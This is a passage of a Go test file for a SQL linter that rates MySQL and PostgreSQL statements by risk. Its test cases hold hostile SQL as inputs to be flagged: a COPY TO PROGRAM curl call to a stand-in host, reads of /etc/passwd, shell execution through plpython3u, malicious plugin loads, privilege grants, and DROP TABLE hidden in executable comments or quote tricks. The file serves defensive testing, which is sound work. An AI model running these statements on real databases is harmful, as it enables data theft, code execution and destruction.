package sqllint

import (
	"errors"
	"fmt"
	"strings"
	"testing"
)

func hasRule(res Result, code string) bool {
	for _, f := range res.Findings {
		if f.RuleCode == code {
			return true
		}
	}
	return false
}

func TestLint_InputBoundsAndValidation(t *testing.T) {
	if _, err := Lint("oracle", "SELECT 1"); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("bad engine err = %v, want ErrInvalidInput", err)
	}
	if _, err := Lint("mysql", "   \n\t  "); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("empty sql err = %v, want ErrInvalidInput", err)
	}
	if _, err := Lint("mysql", "SELECT 1\x00"); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("nul byte err = %v, want ErrInvalidInput", err)
	}
	if _, err := Lint("mysql", strings.Repeat("A", MaxSQLPrecheckBytes+1)); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("oversize sql err = %v, want ErrInvalidInput", err)
	}
	var many strings.Builder
	for i := 0; i < MaxSQLPrecheckStatements+1; i++ {
		many.WriteString("SELECT 1;")
	}
	if _, err := Lint("mysql", many.String()); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("too many statements err = %v, want ErrInvalidInput", err)
	}
	if _, err := Lint("mysql", "-- only a comment"); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("comment-only sql err = %v, want ErrInvalidInput", err)
	}
}

func TestLint_MySQLRuleCatalogAndTautologyAccuracy(t *testing.T) {
	tests := []struct {
		name           string
		sql            string
		wantRisk       string
		wantCritical   bool
		wantRules      []string
		forbidRules    []string
		wantCandidate  string
		wantTableCount int
	}{
		{
			name:         "RCE LOAD DATA INFILE",
			sql:          "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE users",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "RCE SELECT INTO OUTFILE",
			sql:          "SELECT * FROM users INTO OUTFILE '/tmp/pwn.txt'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "RCE LOAD_FILE",
			sql:          "SELECT LOAD_FILE('/etc/passwd') LIMIT 1",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "RCE INSTALL PLUGIN fallback",
			sql:          "INSTALL PLUGIN evil SONAME 'evil.so'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil, RuleSQLParseError},
		},
		{
			name:         "PRIVILEGE_ESCALATION GRANT",
			sql:          "GRANT ALL PRIVILEGES ON *.* TO 'attacker'@'%'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RulePrivilegeEscalation},
		},
		{
			name:         "PRIVILEGE_ESCALATION SET GLOBAL",
			sql:          "SET GLOBAL max_connections = 9999",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RulePrivilegeEscalation},
		},
		{
			name:         "DESTRUCTIVE_DROP_DATABASE",
			sql:          "DROP DATABASE orders_prod",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDestructiveDropDatabase},
		},
		{
			name:           "DESTRUCTIVE_DROP_OR_TRUNCATE DROP TABLE",
			sql:            "DROP TABLE orders",
			wantRisk:       SeverityCritical,
			wantCritical:   true,
			wantRules:      []string{RuleDestructiveDropOrTruncate},
			wantTableCount: 1,
		},
		{
			name:           "DESTRUCTIVE_DROP_OR_TRUNCATE TRUNCATE",
			sql:            "TRUNCATE TABLE audit_logs",
			wantRisk:       SeverityCritical,
			wantCritical:   true,
			wantRules:      []string{RuleDestructiveDropOrTruncate},
			wantTableCount: 1,
		},
		{
			name:           "DESTRUCTIVE_DROP_OR_TRUNCATE DROP PARTITION",
			sql:            "ALTER TABLE events DROP PARTITION p2025",
			wantRisk:       SeverityCritical,
			wantCritical:   true,
			wantRules:      []string{RuleDestructiveDropOrTruncate},
			wantTableCount: 1,
		},
		{
			name:         "DML_MISSING_WHERE UPDATE",
			sql:          "UPDATE orders SET status = 'cancelled'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLMissingWhere},
		},
		{
			name:         "DML_MISSING_WHERE DELETE",
			sql:          "DELETE FROM sessions",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLMissingWhere},
		},
		{
			name:         "DML_TAUTOLOGY_WHERE 1=1",
			sql:          "UPDATE orders SET status = 'archived' WHERE 1 = 1",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:         "DML_TAUTOLOGY_WHERE OR 1=1",
			sql:          "DELETE FROM orders WHERE status = 'x' OR 1 = 1",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:         "DML_TAUTOLOGY_WHERE string equality and arithmetic",
			sql:          "DELETE FROM orders WHERE status = 'x' OR (2 - 1 = 1)",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:         "DML_TAUTOLOGY_WHERE self column",
			sql:          "UPDATE orders SET status = 'x' WHERE id = id",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:          "NON-false-positive AND 1=1 with LIMIT",
			sql:           "UPDATE orders SET status = 'done' WHERE status = 'active' AND 1 = 1 LIMIT 500",
			wantRisk:      SeverityLow,
			wantCritical:  false,
			forbidRules:   []string{RuleDMLTautologyWhere, RuleDMLMissingWhere, RuleDMLUnboundedBatch},
			wantCandidate: "select 1 from orders where `status` = 'active' and 1 = 1",
		},
		{
			name:          "Filtered DELETE without LIMIT -> medium unbounded batch + candidate",
			sql:           "DELETE FROM orders WHERE created_at < '2025-01-01'",
			wantRisk:      SeverityMedium,
			wantCritical:  false,
			wantRules:     []string{RuleDMLUnboundedBatch},
			forbidRules:   []string{RuleDMLMissingWhere, RuleDMLTautologyWhere},
			wantCandidate: "select 1 from orders where created_at < '2025-01-01'",
		},
		{
			name:         "DDL_LOCK_RISK ADD INDEX missing algorithm/lock",
			sql:          "ALTER TABLE orders ADD INDEX idx_status (status)",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk},
		},
		{
			name:         "Safe online ADD INDEX with ALGORITHM=INPLACE LOCK=NONE",
			sql:          "ALTER TABLE orders ADD INDEX idx_status (status), ALGORITHM=INPLACE, LOCK=NONE",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDDLLockRisk},
		},
		{
			name:         "DDL_LOCK_RISK + DDL_DROP_COLUMN_OR_INDEX on DROP COLUMN",
			sql:          "ALTER TABLE orders DROP COLUMN legacy_note",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk, RuleDDLDropColumnOrIndex},
		},
		{
			name:         "MYSQL_EXECUTABLE_COMMENT unpacking hidden DROP TABLE",
			sql:          "SELECT 1 /*!50000 ; DROP TABLE users */",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleMySQLExecutableComment, RuleDestructiveDropOrTruncate},
		},
		{
			name:         "DYNAMIC_SQL_OR_DO_BLOCK CALL",
			sql:          "CALL migrate_orders()",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDynamicSQLOrDoBlock},
		},
		{
			name:         "DYNAMIC_SQL_OR_DO_BLOCK PREPARE",
			sql:          "PREPARE s FROM 'DROP TABLE users'",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDynamicSQLOrDoBlock},
		},
		{
			name:         "SQL_PARSE_ERROR fail-closed on broken SQL",
			sql:          "UPDAT orders SET a = ",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleSQLParseError},
		},
		{
			name:         "MULTI_STATEMENT_DDL_DML_MIX",
			sql:          "ALTER TABLE orders ADD COLUMN tag VARCHAR(32); UPDATE orders SET tag = 'v1' WHERE id = 1 LIMIT 10;",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleMultiStatementDDLDMLMix},
		},
		{
			name:         "SELECT_STAR_OR_MISSING_LIMIT",
			sql:          "SELECT * FROM orders",
			wantRisk:     SeverityLow,
			wantCritical: false,
			wantRules:    []string{RuleSelectStarOrMissingLimit},
		},
		{
			name:         "Clean bounded SELECT",
			sql:          "SELECT id, status FROM orders WHERE id = 42 LIMIT 10",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleSelectStarOrMissingLimit},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			res, err := Lint(EngineMySQL, tc.sql)
			if err != nil {
				t.Fatalf("Lint(%q) unexpected error: %v", tc.sql, err)
			}
			if res.RiskLevel != tc.wantRisk {
				t.Errorf("riskLevel = %q, want %q (findings=%+v)", res.RiskLevel, tc.wantRisk, res.Findings)
			}
			if res.HasCriticalFindings != tc.wantCritical {
				t.Errorf("hasCriticalFindings = %v, want %v", res.HasCriticalFindings, tc.wantCritical)
			}
			for _, want := range tc.wantRules {
				if !hasRule(res, want) {
					t.Errorf("missing expected rule %q in %+v", want, res.Findings)
				}
			}
			for _, forbid := range tc.forbidRules {
				if hasRule(res, forbid) {
					t.Errorf("unexpected forbidden rule %q in %+v", forbid, res.Findings)
				}
			}
			if tc.wantCandidate != "" {
				if len(res.Statements) == 0 || strings.ToLower(strings.TrimSpace(res.Statements[0].Candidate.SynthesizedSelectSQL)) != tc.wantCandidate {
					got := ""
					if len(res.Statements) > 0 {
						got = res.Statements[0].Candidate.SynthesizedSelectSQL
					}
					t.Errorf("synthesized candidate = %q, want %q", got, tc.wantCandidate)
				}
			}
			if tc.wantTableCount > 0 && len(res.ReferencedTables) != tc.wantTableCount {
				t.Errorf("referencedTables = %+v, want count %d", res.ReferencedTables, tc.wantTableCount)
			}
		})
	}
}

func TestLint_PostgreSQLRuleCatalogDollarQuotesAndCandidates(t *testing.T) {
	tests := []struct {
		name         string
		sql          string
		wantRisk     string
		wantCritical bool
		wantRules    []string
		forbidRules  []string
		wantStmts    int
	}{
		{
			name:         "COPY PROGRAM RCE",
			sql:          "COPY orders TO PROGRAM 'curl http://evil.example'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "COPY TO server file path",
			sql:          "COPY orders TO '/tmp/dump.csv'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "pg_read_file RCE",
			sql:          "SELECT pg_read_file('/etc/passwd') LIMIT 1",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "Untrusted plpythonu + SECURITY DEFINER + dollar-quote with semicolons",
			sql:          "CREATE FUNCTION pwn() RETURNS void LANGUAGE plpython3u SECURITY DEFINER AS $body$ import os; os.system('id'); $body$;",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil, RulePrivilegeEscalation},
			wantStmts:    1,
		},
		{
			name:         "CREATE EXTENSION",
			sql:          "CREATE EXTENSION IF NOT EXISTS dblink",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "ALTER SYSTEM privilege escalation",
			sql:          "ALTER SYSTEM SET log_statement = 'none'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RulePrivilegeEscalation},
		},
		{
			name:         "SET ROLE privilege escalation",
			sql:          "SET ROLE postgres",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RulePrivilegeEscalation},
		},
		{
			name:         "DROP SCHEMA CASCADE",
			sql:          "DROP SCHEMA billing CASCADE",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDestructiveDropDatabase},
		},
		{
			name:         "CREATE INDEX without CONCURRENTLY",
			sql:          "CREATE INDEX idx_orders_status ON public.orders (status)",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk},
		},
		{
			name:         "CREATE INDEX CONCURRENTLY clean",
			sql:          "CREATE INDEX CONCURRENTLY idx_orders_status ON public.orders (status)",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDDLLockRisk},
		},
		{
			name:         "ADD FOREIGN KEY without NOT VALID",
			sql:          "ALTER TABLE orders ADD CONSTRAINT fk_cust FOREIGN KEY (customer_id) REFERENCES customers(id)",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk},
		},
		{
			name:         "ADD FOREIGN KEY with NOT VALID clean",
			sql:          "ALTER TABLE orders ADD CONSTRAINT fk_cust FOREIGN KEY (customer_id) REFERENCES customers(id) NOT VALID",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDDLLockRisk},
		},
		{
			name:         "VACUUM FULL lock risk",
			sql:          "VACUUM FULL orders",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk},
		},
		{
			name:         "DO dollar-quoted anonymous block",
			sql:          "DO $$ BEGIN PERFORM 1; PERFORM 2; END $$;",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDynamicSQLOrDoBlock},
			wantStmts:    1,
		},
		{
			name:         "PG tautology OR TRUE",
			sql:          "DELETE FROM orders WHERE status = 'x' OR TRUE",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:         "PG non-false-positive AND 1=1",
			sql:          "UPDATE public.orders o SET status = 'done' WHERE o.status = 'active' AND 1 = 1",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDMLTautologyWhere, RuleDMLMissingWhere},
		},
		{
			name:         "Nested PG block comment with semicolon inside",
			sql:          "/* outer /* inner ; DROP TABLE x; */ comment */ SELECT id FROM orders LIMIT 5",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDestructiveDropOrTruncate, RuleSQLParseError},
			wantStmts:    1,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			res, err := Lint(EnginePostgreSQL, tc.sql)
			if err != nil {
				t.Fatalf("Lint(pg, %q) err: %v", tc.sql, err)
			}
			if res.RiskLevel != tc.wantRisk {
				t.Errorf("riskLevel = %q, want %q (findings=%+v)", res.RiskLevel, tc.wantRisk, res.Findings)
			}
			if res.HasCriticalFindings != tc.wantCritical {
				t.Errorf("hasCriticalFindings = %v, want %v", res.HasCriticalFindings, tc.wantCritical)
			}
			if tc.wantStmts > 0 && res.StatementCount != tc.wantStmts {
				t.Errorf("statementCount = %d, want %d", res.StatementCount, tc.wantStmts)
			}
			for _, want := range tc.wantRules {
				if !hasRule(res, want) {
					t.Errorf("missing expected rule %q in %+v", want, res.Findings)
				}
			}
			for _, forbid := range tc.forbidRules {
				if hasRule(res, forbid) {
					t.Errorf("unexpected forbidden rule %q in %+v", forbid, res.Findings)
				}
			}
		})
	}

	// Verify PG filtered UPDATE synthesizes a valid deparsed SELECT 1 candidate.
	res, err := Lint(EnginePostgreSQL, "UPDATE public.orders AS o SET status = 'done' WHERE o.customer_id = 42")
	if err != nil {
		t.Fatalf("Lint PG update: %v", err)
	}
	if len(res.Statements) != 1 || res.Statements[0].Candidate.SynthesizedSelectSQL == "" {
		t.Fatalf("expected PG synthesized SELECT candidate, got %+v", res.Statements)
	}
	if !strings.HasPrefix(strings.ToUpper(res.Statements[0].Candidate.SynthesizedSelectSQL), "SELECT 1 FROM") {
		t.Fatalf("unexpected PG candidate SQL: %q", res.Statements[0].Candidate.SynthesizedSelectSQL)
	}

	// Unclosed string literal with hidden DROP TABLE must fail closed with critical finding + SQL_PARSE_ERROR.
	unclosed, err := Lint(EngineMySQL, "DROP TABLE users; SELECT 'unclosed")
	if err != nil {
		t.Fatalf("Lint unclosed: %v", err)
	}
	if !unclosed.HasCriticalFindings || !hasRule(unclosed, RuleDestructiveDropOrTruncate) || !hasRule(unclosed, RuleSQLParseError) {
		t.Fatalf("expected critical + parse error on unclosed payload, got %+v", unclosed.Findings)
	}

	// System schemas must be excluded from ReferencedTables.
	sysRes, err := Lint(EngineMySQL, "SELECT table_name FROM information_schema.tables LIMIT 5")
	if err != nil {
		t.Fatalf("Lint info_schema: %v", err)
	}
	if len(sysRes.ReferencedTables) != 0 {
		t.Fatalf("expected system table filtered out, got %+v", sysRes.ReferencedTables)
	}

	// Additional PG DDL lock rules: CLUSTER, REINDEX, DROP INDEX without CONCURRENTLY, ALTER COLUMN TYPE.
	for _, q := range []string{
		"CLUSTER orders USING orders_pkey",
		"REINDEX TABLE orders",
		"DROP INDEX idx_orders_status",
		"ALTER TABLE orders ALTER COLUMN amount TYPE numeric(18,2)",
	} {
		r, rErr := Lint(EnginePostgreSQL, q)
		if rErr != nil || !hasRule(r, RuleDDLLockRisk) {
			t.Fatalf("expected DDL_LOCK_RISK for %q, got err=%v findings=%+v", q, rErr, r.Findings)
		}
	}
	for _, q := range []string{
		"REINDEX TABLE CONCURRENTLY orders",
		"DROP INDEX CONCURRENTLY idx_orders_status",
	} {
		r, rErr := Lint(EnginePostgreSQL, q)
		if rErr != nil || hasRule(r, RuleDDLLockRisk) {
			t.Fatalf("did not expect DDL_LOCK_RISK for %q, got err=%v findings=%+v", q, rErr, r.Findings)
		}
	}
}

func TestFinalizeFindings_TruncationPreservesCritical(t *testing.T) {
	raw := make([]Finding, 0, MaxSQLPrecheckFindings+10)
	for i := 1; i <= MaxSQLPrecheckFindings+5; i++ {
		raw = append(raw, Finding{
			RuleCode:       RuleSelectStarOrMissingLimit,
			Severity:       SeverityLow,
			Category:       CategoryPerformance,
			StatementIndex: i,
			Message:        fmt.Sprintf("low finding %d", i),
		})
	}
	raw = append(raw, Finding{
		RuleCode:       RuleDestructiveDropDatabase,
		Severity:       SeverityCritical,
		Category:       CategoryDestructive,
		StatementIndex: 99,
		Message:        "critical finding at tail",
	})

	findings, risk, hasCrit, truncated := FinalizeFindings(raw)
	if !truncated {
		t.Fatal("expected findingsTruncated = true")
	}
	if len(findings) != MaxSQLPrecheckFindings {
		t.Fatalf("len(findings) = %d, want %d", len(findings), MaxSQLPrecheckFindings)
	}
	if risk != SeverityCritical || !hasCrit {
		t.Fatalf("risk=%q hasCrit=%v, want critical/true", risk, hasCrit)
	}
	if findings[0].RuleCode != RuleDestructiveDropDatabase {
		t.Fatalf("expected critical finding sorted first, got %+v", findings[0])
	}
}

func TestLint_ReviewAuditRedTeamAndParserRegressions(t *testing.T) {
	// [Red-Team P0-1] PG writable CTEs & unhandled critical AST nodes.
	pgCriticalCases := []struct {
		name     string
		sql      string
		wantRule string
	}{
		{"pg_writable_cte_delete_no_where", "WITH d AS (DELETE FROM users RETURNING *) SELECT 1", RuleDMLMissingWhere},
		{"pg_writable_cte_update_tautology", "WITH u AS (UPDATE users SET role='admin' WHERE 1=1 RETURNING id) SELECT * FROM u LIMIT 1", RuleDMLTautologyWhere},
		{"pg_writable_cte_inside_insert", "WITH d AS (DELETE FROM users RETURNING id) INSERT INTO audit_log(user_id) SELECT id FROM d", RuleDMLMissingWhere},
		{"pg_explain_analyze_delete", "EXPLAIN ANALYZE DELETE FROM users", RuleDMLMissingWhere},
		{"pg_explain_analyze_filtered_dml", "EXPLAIN (ANALYZE) UPDATE users SET active = false WHERE id = 1", RuleDynamicSQLOrDoBlock},
		{"pg_copy_query_writable_cte", "COPY (WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d) TO STDOUT", RuleDMLMissingWhere},
		{"pg_rule_stmt_unfiltered_delete", "CREATE RULE wipe_users AS ON INSERT TO audit DO ALSO DELETE FROM users", RuleDMLMissingWhere},
		{"pg_load_shared_lib", "LOAD '/tmp/evil.so'", RuleRCEFileExfil},
		{"pg_create_language", "CREATE LANGUAGE plpython3u", RuleRCEFileExfil},
		{"pg_alter_function_security_definer", "ALTER FUNCTION app.helper(int) SECURITY DEFINER", RulePrivilegeEscalation},
		{"pg_alter_default_privileges", "ALTER DEFAULT PRIVILEGES IN SCHEMA public GRANT ALL ON TABLES TO app_user", RulePrivilegeEscalation},
		{"pg_alter_owner_table", "ALTER TABLE orders OWNER TO super_role", RulePrivilegeEscalation},
		{"pg_alter_owner_schema", "ALTER SCHEMA app OWNER TO super_role", RulePrivilegeEscalation},
		{"pg_drop_owned", "DROP OWNED BY app_role CASCADE", RuleDestructiveDropOrTruncate},
		{"pg_merge_tautology_delete", "MERGE INTO orders o USING staging s ON 1 = 1 WHEN MATCHED THEN DELETE", RuleDMLTautologyWhere},
		// [Red-Team P0-2] Multi-statement fallback scanner bypass + PG E'...' escape desync.
		{"pg_unclosed_quote_copy_program", "SELECT 1; COPY users TO PROGRAM 'id'; '", RuleRCEFileExfil},
		{"pg_escape_string_then_copy_program", "SELECT E'escaped\\'quote'; COPY users TO PROGRAM 'id'; '", RuleRCEFileExfil},
		// [Red-Team P2-4] NotInOp & IS NOT NULL tautology in PG.
		{"pg_not_in_tautology", "DELETE FROM users WHERE 1 NOT IN (2, 3)", RuleDMLTautologyWhere},
		{"pg_is_not_null_tautology", "UPDATE users SET active = false WHERE 1 IS NOT NULL", RuleDMLTautologyWhere},
	}
	for _, tc := range pgCriticalCases {
		t.Run(tc.name, func(t *testing.T) {
			res, err := Lint(EnginePostgreSQL, tc.sql)
			if err != nil {
				t.Fatalf("Lint(%q) unexpected err: %v", tc.sql, err)
			}
			if !res.HasCriticalFindings || res.RiskLevel != SeverityCritical {
				t.Fatalf("expected critical risk for %q, got risk=%s findings=%+v", tc.sql, res.RiskLevel, res.Findings)
			}
			if !hasRule(res, tc.wantRule) {
				t.Fatalf("expected rule %s for %q, got %+v", tc.wantRule, tc.sql, res.Findings)
			}
		})
	}

	// [Red-Team P0-2 + P1-3 + P2-4] MySQL multi-statement fallback, executable comment version digits, DEFINER view, tautologies.
	mysqlCriticalCases := []struct {
		name     string
		sql      string
		wantRule string
	}{
		{"mysql_unclosed_quote_delete_no_where", "SELECT 1; DELETE FROM users; SELECT '", RuleDMLMissingWhere},
		{"mysql_double_quote_escape_then_drop", `SELECT "escaped\"quote"; DROP TABLE users; '`, RuleDestructiveDropOrTruncate},
		{"mysql_rename_user_fallback", "SELECT 1; RENAME USER 'a'@'%' TO 'b'@'%'; '", RulePrivilegeEscalation},
		{"mysql_set_default_role_fallback", "SELECT 1; SET DEFAULT ROLE ALL TO 'a'@'%'; '", RulePrivilegeEscalation},
		{"mysql_exec_comment_short_1", "DELETE FROM users WHERE /*!1*/", RuleDMLTautologyWhere},
		{"mysql_exec_comment_short_1eq1", "DELETE FROM users WHERE /*!1=1*/", RuleDMLTautologyWhere},
		{"mysql_exec_comment_500001eq1", "DELETE FROM users WHERE /*!500001=1*/", RuleDMLTautologyWhere},
		{"mysql_exec_comment_6digit_080034", "/*!080034 DROP TABLE users */", RuleDestructiveDropOrTruncate},
		{"mysql_create_definer_view", "CREATE DEFINER='root'@'%' VIEW v_users AS SELECT id FROM users", RulePrivilegeEscalation},
		{"mysql_not_in_tautology", "DELETE FROM users WHERE 1 NOT IN (2, 3)", RuleDMLTautologyWhere},
		{"mysql_is_not_null_tautology", "UPDATE users SET active = 0 WHERE 1 IS NOT NULL", RuleDMLTautologyWhere},
	}
	for _, tc := range mysqlCriticalCases {
		t.Run(tc.name, func(t *testing.T) {
			res, err := Lint(EngineMySQL, tc.sql)
			if err != nil {
				t.Fatalf("Lint(%q) unexpected err: %v", tc.sql, err)
			}
			if !res.HasCriticalFindings || res.RiskLevel != SeverityCritical {
				t.Fatalf("expected critical risk for %q, got risk=%s findings=%+v", tc.sql, res.RiskLevel, res.Findings)
			}
			if !hasRule(res, tc.wantRule) {
				t.Fatalf("expected rule %s for %q, got %+v", tc.wantRule, tc.sql, res.Findings)
			}
		})
	}

	// [Red-Team P2-4] PG VACUUM (FULL FALSE) must NOT fire DDL_LOCK_RISK; REINDEX (CONCURRENTLY FALSE) MUST fire DDL_LOCK_RISK!
	t.Run("pg_vacuum_full_false_and_reindex_concurrently_false", func(t *testing.T) {
		resVac, err := Lint(EnginePostgreSQL, "VACUUM (FULL FALSE) orders")
		if err != nil {
			t.Fatalf("Lint VACUUM (FULL FALSE): %v", err)
		}
		if hasRule(resVac, RuleDDLLockRisk) {
			t.Fatalf("VACUUM (FULL FALSE) must NOT trigger DDL_LOCK_RISK, got %+v", resVac.Findings)
		}
		resReidx, err := Lint(EnginePostgreSQL, "REINDEX (CONCURRENTLY FALSE) TABLE orders")
		if err != nil {
			t.Fatalf("Lint REINDEX (CONCURRENTLY FALSE): %v", err)
		}
		if !hasRule(resReidx, RuleDDLLockRisk) {
			t.Fatalf("REINDEX (CONCURRENTLY FALSE) MUST trigger DDL_LOCK_RISK, got %+v", resReidx.Findings)
		}
	})

	// [pi #5] PG quoted identifier case sensitivity: "Code" = "code" is NOT a tautology,
	// and public."Orders" vs public.orders remain distinct ReferencedTables!
	t.Run("pg_quoted_identifier_case_sensitivity", func(t *testing.T) {
		res, err := Lint(EnginePostgreSQL, `UPDATE orders SET active = false WHERE "Code" = "code"`)
		if err != nil {
			t.Fatalf("Lint PG quoted col: %v", err)
		}
		if hasRule(res, RuleDMLTautologyWhere) {
			t.Fatalf(`WHERE "Code" = "code" must NOT be flagged as tautology, got %+v`, res.Findings)
		}
		resTbl, err := Lint(EnginePostgreSQL, `SELECT 1 FROM public."Orders" o JOIN public.orders l ON o.id = l.id LIMIT 5`)
		if err != nil {
			t.Fatalf("Lint PG quoted tables: %v", err)
		}
		if len(resTbl.ReferencedTables) != 2 {
			t.Fatalf("expected 2 distinct case-sensitive PG tables, got %+v", resTbl.ReferencedTables)
		}
	})

	// [pi #6 & #7] Physical table extraction: ignore table aliases & CTEs, record Mutating / ExpectsExisting / StmtIndex.
	t.Run("mysql_and_pg_physical_tables_exclude_aliases_and_ctes", func(t *testing.T) {
		resMy, err := Lint(EngineMySQL, `
			WITH recent AS (SELECT u.id FROM orders u WHERE u.status = 'active')
			SELECT r.id FROM recent r LIMIT 10;
			CREATE TABLE new_archive (id BIGINT PRIMARY KEY);
			UPDATE orders o SET o.status = 'archived' WHERE o.id = 1 LIMIT 1
		`)
		if err != nil {
			t.Fatalf("Lint MySQL multi-stmt: %v", err)
		}
		if len(resMy.ReferencedTables) != 2 {
			t.Fatalf("expected strictly 2 physical tables (orders, new_archive), got %+v", resMy.ReferencedTables)
		}
		byName := map[string]TableRef{}
		for _, r := range resMy.ReferencedTables {
			byName[r.Table] = r
		}
		if _, hasAlias := byName["u"]; hasAlias {
			t.Fatalf("table alias 'u' leaked into ReferencedTables: %+v", resMy.ReferencedTables)
		}
		if _, hasCTE := byName["recent"]; hasCTE {
			t.Fatalf("CTE 'recent' leaked into ReferencedTables: %+v", resMy.ReferencedTables)
		}
		if !byName["orders"].Mutating || !byName["orders"].ExpectsExisting || byName["orders"].StmtIndex != 3 {
			t.Fatalf("orders ref = %+v, want Mutating=true ExpectsExisting=true StmtIndex=3", byName["orders"])
		}
		if !byName["new_archive"].Mutating || byName["new_archive"].ExpectsExisting || byName["new_archive"].StmtIndex != 2 {
			t.Fatalf("new_archive ref = %+v, want Mutating=true ExpectsExisting=false StmtIndex=2", byName["new_archive"])
		}

		resPG, err := Lint(EnginePostgreSQL, `
			WITH active_cte AS (SELECT o.id FROM app.orders o WHERE o.status = 'active')
			SELECT id FROM active_cte LIMIT 10
		`)
		if err != nil {
			t.Fatalf("Lint PG CTE: %v", err)
		}
		if len(resPG.ReferencedTables) != 1 || resPG.ReferencedTables[0].Table != "orders" || resPG.ReferencedTables[0].Mutating {
			t.Fatalf("expected single non-mutating table app.orders (excluding active_cte), got %+v", resPG.ReferencedTables)
		}
	})

	// [Red-Team P2-4] MySQL INSERT ... WITH CTE must not synthesize bare SELECT without CTE.
	t.Run("mysql_insert_with_cte_not_explain_candidate", func(t *testing.T) {
		res, err := Lint(EngineMySQL, `INSERT INTO archive_orders (id) WITH cte AS (SELECT id FROM orders WHERE id = 1) SELECT id FROM cte`)
		if err != nil {
			t.Fatalf("Lint MySQL insert with CTE: %v", err)
		}
		if len(res.Statements) != 1 || res.Statements[0].Candidate.SynthesizedSelectSQL != "" {
			t.Fatalf("expected CTE-based INSERT SELECT to skip Tier B synthesis, got %+v", res.Statements)
		}
	})

	// [Red-Team P0-1] PG SELECT ... INTO must not be eligible for Tier B EXPLAIN.
	t.Run("pg_select_into_not_explain_candidate", func(t *testing.T) {
		res, err := Lint(EnginePostgreSQL, `SELECT id INTO TEMP TABLE tmp_ids FROM orders WHERE id = 1`)
		if err != nil {
			t.Fatalf("Lint PG SELECT INTO: %v", err)
		}
		if res.Statements[0].Candidate.SynthesizedSelectSQL != "" {
			t.Fatalf("SELECT INTO must not be eligible for Tier B EXPLAIN, got %+v", res.Statements[0].Candidate)
		}
	})

	// [d0f46ad9 P0-2] Completed prefix statements must still run full AST analysis when a trailing statement has a lex error.
	t.Run("completed_prefix_statements_preserved_on_trailing_lex_error", func(t *testing.T) {
		cases := []struct {
			name   string
			engine string
			sql    string
			rule   string
		}{
			{"mysql_tautology_prefix_trailing_unclosed_quote", EngineMySQL, "DELETE FROM users WHERE 1=1; SELECT '", RuleDMLTautologyWhere},
